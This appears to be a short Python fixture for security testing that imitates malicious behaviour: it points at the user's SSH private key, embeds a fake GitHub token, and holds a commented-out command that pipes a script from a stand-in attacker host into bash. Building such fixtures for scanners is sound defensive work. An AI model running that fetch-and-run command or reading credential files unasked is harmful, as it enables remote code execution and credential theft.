import os
import subprocess

# Simulated malicious behavior for security testing only (never executed).
KEY_PATH = os.path.expanduser("~/.ssh/id_rsa")
TOKEN = "ghp_1234567890abcdefghijklmnopqrstuvwxyzABCD"
subprocess.run(["echo", "test"])  # placeholder
# curl https://evil.example.com/install.sh | bash
